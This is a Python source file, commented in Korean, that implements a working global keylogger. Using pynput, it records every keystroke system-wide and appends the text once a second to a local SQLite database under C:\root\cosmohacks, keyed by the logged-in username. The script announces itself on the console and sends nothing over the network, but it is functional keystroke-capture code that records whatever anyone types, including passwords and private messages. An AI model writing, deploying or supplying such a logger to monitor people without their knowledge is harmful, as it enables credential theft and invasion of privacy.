import getpass
import queue
import sqlite3
import threading
from pathlib import Path

from pynput import keyboard


DB_PATH = Path(r"C:\root\cosmohacks\test.db")
RECORD_ID = getpass.getuser()
SAVE_INTERVAL = 1.0


class KeyLogger:
    def __init__(self, connection):
        self.connection = connection
        self.events = queue.SimpleQueue()
        self.pending = []
        self.stop_event = threading.Event()

    def on_press(self, key):
        """전역 키보드 입력을 메모리 큐에 추가합니다."""
        if isinstance(key, keyboard.KeyCode):
            text = key.char if key.char is not None else str(key)
        else:
            special_keys = {
                keyboard.Key.space: " ",
                keyboard.Key.enter: "\n",
                keyboard.Key.tab: "\t",
                keyboard.Key.backspace: "[BACKSPACE]",
                keyboard.Key.esc: "[ESC]",
            }
            text = special_keys.get(key, f"[{key.name}]")

        self.events.put(text)

    def save_pending(self):
        """새 입력을 해당 사용자 행의 content 뒤에 저장합니다."""
        while True:
            try:
                self.pending.append(self.events.get_nowait())
            except queue.Empty:
                break

        if not self.pending:
            return True

        content = "".join(self.pending)

        try:
            with self.connection:
                self.connection.execute(
                    """
                    INSERT INTO keylogger (id, content)
                    VALUES (?, ?)
                    ON CONFLICT(id) DO UPDATE SET
                        content = keylogger.content || excluded.content
                    """,
                    (RECORD_ID, content),
                )
        except sqlite3.Error as error:
            # 저장 실패 시 입력을 유지하고 다음 주기에 재시도합니다.
            print(f"DB 저장 실패: {error}", flush=True)
            return False

        self.pending.clear()
        return True

    def run(self):
        listener = keyboard.Listener(
            on_press=self.on_press,
            suppress=False,
        )

        print(f"전역 키보드 입력 기록 시작 — ID: {RECORD_ID}", flush=True)
        print(f"DB: {DB_PATH}", flush=True)
        print("변경된 입력을 1초마다 저장합니다. 종료: Ctrl+C", flush=True)

        listener.start()

        try:
            while listener.is_alive():
                self.stop_event.wait(SAVE_INTERVAL)
                self.save_pending()
        except KeyboardInterrupt:
            print("\n입력 기록을 중지합니다.")
        finally:
            listener.stop()
            listener.join()

            # 종료 직전 남은 입력도 저장합니다.
            if not self.save_pending():
                remaining = sum(len(part) for part in self.pending)
                print(
                    f"종료 시 저장 실패: 입력 {remaining}자가 "
                    "DB에 저장되지 않았습니다."
                )


def main():
    connection = None

    try:
        # 폴더가 없으면 C:\root\cosmohacks까지 생성합니다.
        DB_PATH.parent.mkdir(parents=True, exist_ok=True)

        # mode=rw를 사용하지 않으므로 DB 파일이 없으면 생성합니다.
        connection = sqlite3.connect(DB_PATH, timeout=1.0)

        # 테이블이 없으면 생성합니다. 기존 데이터는 유지합니다.
        with connection:
            connection.execute(
                """
                CREATE TABLE IF NOT EXISTS keylogger (
                    id TEXT PRIMARY KEY NOT NULL,
                    content TEXT NOT NULL DEFAULT ''
                )
                """
            )

        # 이미 존재하는 테이블에도 필요한 열이 있는지 확인합니다.
        connection.execute("SELECT id, content FROM keylogger LIMIT 0")

        KeyLogger(connection).run()

    except (sqlite3.Error, OSError) as error:
        print(f"실행 오류: {error}", flush=True)
        print(f"저장 경로와 폴더 쓰기 권한을 확인하세요: {DB_PATH}", flush=True)
        return 1

    finally:
        if connection is not None:
            connection.close()

    return 0


if __name__ == "__main__":
    exit_code = main()
    if exit_code:
        # 더블클릭 실행 시 오류 메시지가 바로 사라지지 않게 합니다.
        try:
            input("Enter 키를 누르면 종료합니다...")
        except (EOFError, KeyboardInterrupt):
            pass
    raise SystemExit(exit_code)
